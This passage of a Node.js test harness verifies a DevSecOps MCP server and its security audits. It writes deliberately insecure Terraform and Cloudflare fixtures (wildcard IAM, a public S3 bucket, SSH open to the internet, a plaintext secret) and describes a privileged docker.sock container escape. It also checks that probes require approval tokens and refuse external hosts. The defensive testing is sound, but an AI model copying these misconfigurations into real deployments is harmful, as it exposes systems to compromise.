  fs.writeFileSync(path.join(cloudRed, 'wrangler.jsonc'), '{"name":"w","vars":{"API_SECRET":"live_secret_987654"},"compatibility_flags":["nodejs_compat"]}\n');
  fs.writeFileSync(path.join(cloudRed, 'main.tf'), [
    'resource "aws_iam_policy" "p" { policy = jsonencode({ Statement = [{ Action = "*", Resource = "*" }] }) }',
    'resource "aws_s3_bucket" "b" { acl = "public-read" }',
    'resource "aws_security_group" "sg" { ingress { from_port = 22 to_port = 22 cidr_blocks = ["0.0.0.0/0"] } }',
    'resource "aws_instance" "ec2" { metadata_options { http_tokens = "optional" } root_block_device { encrypted = false } }'
  ].join('\n'));
  const crRep = auditCloudIac(cloudRed);
  const crCtrls = new Set(crRep.findings.map(f => f.control));
  for (const c of ['CF-01', 'CF-02', 'CF-03', 'CF-05', 'TF-01', 'TF-02', 'TF-03', 'TF-04']) {
    assert.ok(crCtrls.has(c), `Cloud IaC RED missing ${c}`);
  }
  fs.writeFileSync(path.join(cloudGreen, 'wrangler.jsonc'), '{"name":"w","compatibility_flags":["nodejs_compat","global_fetch_strictly_public"],"observability":{"enabled":true,"traces":{"enabled":true}},"limits":{"cpu_ms":50}}\n');
  fs.writeFileSync(path.join(cloudGreen, 'main.tf'), 'resource "aws_instance" "ec2" { metadata_options { http_tokens = "required" } root_block_device { encrypted = true } }\n');
  const cgRep = auditCloudIac(cloudGreen);
  assert.equal(cgRep.findings_count, 0, `Cloud IaC GREEN had findings: ${JSON.stringify(cgRep.findings)}`);
  record('L6StaffSkills', 'cloud-iac-iam-hardening (Cloudflare CF-01..05 + Terraform TF-01..04 Red/Green)', true, `RED=${crRep.findings_count} caught, GREEN=0`);

  // Skill 17: ai-llm-redteam-and-mcp-proxy (20-Scenario Live ASR=0% + 0% False Refusal + Live MCP Pinning)
  const rtRep = runAiRedteamEval();
  assert.equal(rtRep.gate_passed, true, `AI Red-Team eval failed: ASR=${rtRep.attack_success_rate_pct}%, FRR=${rtRep.false_refusal_rate_pct}%`);
  record('L6StaffSkills', 'ai-llm-redteam-and-mcp-proxy (20/20 live attacks blocked, ASR=0%, live MCP pinned)', true, `SHA256=${rtRep.live_mcp_registry_sha256.slice(0, 16)}...`);

  // L3 Live Verifiers: syntax check all 5 harnesses + run closed-loop Purple-Team SIEM/Sigma Replay live
  const skillsRoot = path.resolve(__dirname, '..', '..');
  const l3Scripts = [
    path.join(skillsRoot, 'container-k8s-hardening', 'scripts', 'verify-k8s-live.mjs'),
    path.join(skillsRoot, 'supply-chain-sbom-governance', 'scripts', 'verify-supply-chain-live.mjs'),
    path.join(skillsRoot, 'appsec-sast-semgrep-orchestrator', 'scripts', 'verify-sast-semgrep-live.mjs'),
    path.join(skillsRoot, 'cloud-iac-iam-hardening', 'scripts', 'verify-cloud-cspm-live.mjs'),
    path.join(skillsRoot, 'incident-response-playbooks', 'scripts', 'verify-purple-siem-live.mjs')
  ];
  for (const s of l3Scripts) {
    assert.ok(fs.existsSync(s), `Missing L3 verifier script: ${s}`);
    const chk = spawnSync(process.execPath, ['--check', s], { encoding: 'utf8' });
    assert.equal(chk.status, 0, `Syntax check failed for ${s}: ${chk.stderr}`);
  }
  const siemRun = spawnSync(process.execPath, [l3Scripts[4], '--json'], { encoding: 'utf8', timeout: 30000 });
  assert.equal(siemRun.status, 0, `Closed-loop SIEM replay failed: ${siemRun.stderr || siemRun.stdout}`);
  const siemJson = JSON.parse(siemRun.stdout);
  assert.equal(siemJson.level3_verified, true);
  assert.equal(siemJson.attacks_blocked, siemJson.attacks_total);
  assert.equal(siemJson.sigma_rules_detected, siemJson.attacks_total);
  assert.equal(siemJson.benign_false_alerts, 0);
  record('L3LiveHarnesses', 'All 5 L3 live verifiers syntax-valid + Closed-Loop DAST -> SIEM/Sigma Replay live verified', true, `${siemJson.attacks_blocked}/${siemJson.attacks_total} blocked, ${siemJson.sigma_rules_detected}/${siemJson.attacks_total} Sigma detected, 0 FP`);
} catch (err) {
  record('RedGreen', 'Proving suite failure', false, err.message);
} finally {
  fs.rmSync(tmpRoot, { recursive: true, force: true });
}

// ============================================================================
// SECTION 4: FULL MCP SERVER JSON-RPC 2.0 END-TO-END VERIFICATION
// ============================================================================
console.log('\n[4/4] Verifying MCP Server (server.js) Across All Tools, 36 Classes & 7 Playbooks...');

try {
  const syntaxCheck = spawnSync(process.execPath, ['--check', MCP_SERVER_PATH], { encoding: 'utf8' });
  assert.equal(syntaxCheck.status, 0, syntaxCheck.stderr);
  record('MCP', 'node --check server.js', true);

  let reqId = 1;
  const reqs = [];
  const addReq = (method, params) => {
    const id = reqId++;
    reqs.push({ jsonrpc: '2.0', id, method, params });
    return id;
  };

  const idInit = addReq('initialize', { protocolVersion: '2024-11-05', capabilities: {}, clientInfo: { name: 'validator', version: '1.0' } });
  const idPing = addReq('ping', {});
  const idTools = addReq('tools/list', {});
  const idListClasses = addReq('tools/call', { name: 'list_vulnerability_classes', arguments: {} });
  const idListPlaybooks = addReq('tools/call', { name: 'list_incident_playbooks', arguments: {} });

  const idGatePass = addReq('tools/call', {
    name: 'evaluate_7_question_gate',
    arguments: {
      finding_id: 'TEST-PASS-01',
      vuln_class: 'container_escape',
      source_to_sink_evidence: 'Deployment/web mounts /var/run/docker.sock with privileged: true allowing host root execution',
      access_prerequisites: 'standard_user',
      business_impact: 'Full Kubernetes worker node takeover and cross-tenant secret theft',
      is_unique: true,
      is_in_scope: true,
      deterministic_repro_steps: 'node scripts/audit-l1-l7.mjs ./k8s --layer L4 triggers K8S-L4-02',
      target_endpoint: 'k8s/deployment.yaml'
    }
  });
  const idGateReject = addReq('tools/call', {
    name: 'evaluate_7_question_gate',
    arguments: {
      finding_id: 'TEST-REJ-01',
      vuln_class: 'sqli',
      source_to_sink_evidence: 'short',
      access_prerequisites: 'admin',
      business_impact: 'none',
      is_unique: false,
      is_in_scope: true,
      deterministic_repro_steps: 'none',
      target_endpoint: '/x'
    }
  });

  const idRule = addReq('tools/call', { name: 'get_detection_rule', arguments: { technique: 'sqli' } });
  const idKb1 = addReq('tools/call', { name: 'search_security_kb', arguments: { query: 'container-k8s-hardening', max_results: 3 } });
  const idKb2 = addReq('tools/call', { name: 'search_security_kb', arguments: { query: 'ValidatingAdmissionPolicy', max_results: 3 } });

  const pipelineAssets = ['github_actions_workflow', 'sarif_triage_script', 'manifest_contract', 'k8s_hardened_baseline', 'supply_chain_gate_ci', 'semgrep_enterprise_pack', 'reusable_paved_road_ci', 'mcp_policy_proxy'];
  const idPipelines = pipelineAssets.map(asset => [asset, addReq('tools/call', { name: 'get_pipeline_automation', arguments: { asset } })]);
  const idListSkills = addReq('tools/call', { name: 'list_available_skills', arguments: {} });
  const idExplainSkill = addReq('tools/call', {
    name: 'explain_and_request_skill_approval',
    arguments: {
      skill_name: 'container-k8s-hardening',
      target_scope: 'k8s/',
      reasoning: 'Verify L1-L7 compliance before staging deploy',
      planned_actions: 'Read-only static audit via audit-l1-l7.mjs'
    }
  });
  const idProbeNoToken = addReq('tools/call', { name: 'get_wsl_validation_probe', arguments: { vuln_class: 'sqli', target_url: 'http://localhost:3000/api/items' } });

  const batch1 = runMcpBatch(reqs);

  assert.equal(batch1.get(idInit).result.serverInfo.name, 'devsecops-knowledge-base');
  assert.deepEqual(batch1.get(idPing).result, {});
  const toolsList = batch1.get(idTools).result.tools;
  assert.equal(toolsList.length, 11, `Expected 11 MCP tools, got ${toolsList.length}`);
  record('MCP', 'initialize / ping / tools/list', true, `11 tools registered`);

  const classesData = unwrapMcpJson(batch1.get(idListClasses));
  assert.equal(classesData.total_count, 36, `Expected 36 vuln classes, got ${classesData.total_count}`);

  const gatePassData = unwrapMcpJson(batch1.get(idGatePass));
  assert.equal(gatePassData.status, 'PASSED_GATE');
  assert.ok(gatePassData.approval_token && gatePassData.approval_token.startsWith('gate_'), 'Expected cryptographic approval_token');
  assert.equal(unwrapMcpJson(batch1.get(idGateReject)).status, 'REJECTED_OR_DOWNGRADED');
  assert.equal(unwrapMcpJson(batch1.get(idProbeNoToken)).code, 'APPROVAL_TOKEN_REQUIRED', 'Probe without approval_token must be refused');
  assert.equal(unwrapMcpJson(batch1.get(idListSkills)).total_skills, 17);
  assert.equal(unwrapMcpJson(batch1.get(idExplainSkill)).gate_status, 'PENDING_DEVELOPER_APPROVAL');
  record('MCP', '7-Q Gate + approval_token enforcement + Skill Approval Gate', true);

  // Batch 2 in a single stateful MCP process: issue token -> test external host refusal -> test all 14 probes + 36 classes + 7 playbooks
  const probeClasses = [
    'sqli', 'idor', 'ssrf', 'container_escape', 'k8s_psa_check',
    'k8s_rbac_priv_esc', 'k8s_network_exposure', 'k8s_control_plane',
    'k8s_admission_policy', 'supply_chain_cicd', 'ai_agent_sandbox',
    'cloudflare_worker', 'terraform_iac', 'ai_redteam_asr'
  ];
  const reqs2 = [];
  let r2 = 1;
  const classLookupIds = classesData.classes.map(c => [c.id, r2++]);
  for (const [cid, id] of classLookupIds) {
    reqs2.push({ jsonrpc: '2.0', id, method: 'tools/call', params: { name: 'lookup_vulnerability_class', arguments: { vuln_name: cid } } });
  }
  const playbooksData = unwrapMcpJson(batch1.get(idListPlaybooks));
  assert.equal(playbooksData.total_playbooks, 7);
  const pbLookupIds = playbooksData.playbooks.map(p => [p.id, r2++]);
  for (const [pid, id] of pbLookupIds) {
    reqs2.push({ jsonrpc: '2.0', id, method: 'tools/call', params: { name: 'get_incident_playbook', arguments: { incident_type: pid } } });
  }
  const batch2 = runMcpBatch(reqs2);
  const resolvedIds = new Set();
  for (const [cid, id] of classLookupIds) {
    const data = unwrapMcpJson(batch2.get(id));
    assert.ok(!data.error, `lookup_vulnerability_class(${cid}) error: ${data.error}`);
    assert.ok(data.details && !data.details.includes('Details not found in matrix') && data.details.length > 200, `Matrix details missing for ${cid}`);
    resolvedIds.add(cid);
  }
  for (const refId of referencedVulnIds) {
    assert.ok(resolvedIds.has(refId), `Skill table references vuln ID '${refId}' not present in MCP VULN_CLASSES`);
  }
  record('MCP', 'All 36 vulnerability classes & skill table refs', true, `36/36 resolved from matrix; ${referencedVulnIds.size} skill table IDs verified`);

  for (const [pid, id] of pbLookupIds) {
    const data = unwrapMcpJson(batch2.get(id));
    assert.ok(!data.error && data.content && !data.content.includes('empty or missing') && data.content.length > 200, `Playbook missing: ${pid}`);
  }
  record('MCP', 'All 7 incident response playbooks', true, `7/7 non-empty playbooks verified`);

  assert.ok(unwrapMcpJson(batch1.get(idRule)).matches_found > 0);
  assert.ok(unwrapMcpJson(batch1.get(idKb1)).count > 0);
  assert.ok(unwrapMcpJson(batch1.get(idKb2)).count > 0);
  record('MCP', 'get_detection_rule & search_security_kb', true);

  for (const [asset, id] of idPipelines) {
    const d = unwrapMcpJson(batch1.get(id));
    assert.ok(!d.error && d.content && !d.content.endsWith('not found.') && !d.content.endsWith('not extracted.') && d.content.length > 100, `Pipeline asset broken: ${asset}`);
  }
  record('MCP', 'All 8 get_pipeline_automation assets', true, pipelineAssets.join(', '));

  // Stateful interactive probe verification (gate token issued inside same server process)
  const probeScript = `
    const { spawn } = require('child_process');
    const readline = require('readline');
    const child = spawn(process.execPath, [${JSON.stringify(MCP_SERVER_PATH)}], { stdio: ['pipe', 'pipe', 'inherit'] });
    const rl = readline.createInterface({ input: child.stdout });
    const pending = new Map();
    let seq = 1;
    rl.on('line', (line) => {
      const msg = JSON.parse(line);
      const cb = pending.get(msg.id);
      if (cb) { pending.delete(msg.id); cb(msg); }
    });
    const call = (name, args) => new Promise((resolve) => {
      const id = seq++;
      pending.set(id, (m) => resolve(JSON.parse(m.result.content[0].text)));
      child.stdin.write(JSON.stringify({ jsonrpc: '2.0', id, method: 'tools/call', params: { name, arguments: args } }) + '\\n');
    });
    (async () => {
      const gate = await call('evaluate_7_question_gate', {
        finding_id: 'PROBE-AUTH-01', vuln_class: 'sqli',
        source_to_sink_evidence: 'Dynamic SQL concatenation confirmed in staging route handler',
        access_prerequisites: 'standard_user', business_impact: 'Unauthorized DB read',
        is_unique: true, is_in_scope: true, empirical_repro_steps: 'Differential 200 vs 400 on localhost',
        target_endpoint: '/api/items'
      });
      const extRefuse = await call('get_wsl_validation_probe', {
        approval_token: gate.approval_token, vuln_class: 'sqli', target_url: 'https://public-third-party.org/api'
      });
      if (extRefuse.code !== 'TARGET_HOST_NOT_ALLOWED') throw new Error('Failed to refuse external public host');
      for (const vc of ${JSON.stringify(probeClasses)}) {
        const res = await call('get_wsl_validation_probe', {
          approval_token: gate.approval_token, vuln_class: vc, target_url: 'http://localhost:3000/api/test'
        });
        if (res.error || !res.wsl_command || !res.expected_vulnerable_signal || !res.expected_safe_signal) {
          throw new Error('Probe failed for ' + vc + ': ' + JSON.stringify(res));
        }
      }
      child.kill();
      console.log('PROBES_OK');
    })().catch(e => { child.kill(); console.error(e.message); process.exit(1); });
  `;
  const probeRun = spawnSync(process.execPath, ['-e', probeScript], { encoding: 'utf8', timeout: 15000 });
  assert.equal(probeRun.status, 0, probeRun.stderr || probeRun.stdout);
  assert.match(probeRun.stdout, /PROBES_OK/);
  record('MCP', `All ${probeClasses.length} get_wsl_validation_probe classes + external-host perimeter guard`, true);
} catch (err) {
  record('MCP', 'MCP verification error', false, err.message);
}

// ============================================================================
// SUMMARY
// ============================================================================
const passed = results.filter(r => r.ok).length;
const failed = results.filter(r => !r.ok).length;
console.log('\n================================================================================');
console.log(`FINAL RESULT: ${passed}/${results.length} CHECKS PASSED | ${failed} FAILED`);
console.log('================================================================================');
if (failed > 0) process.exit(1);
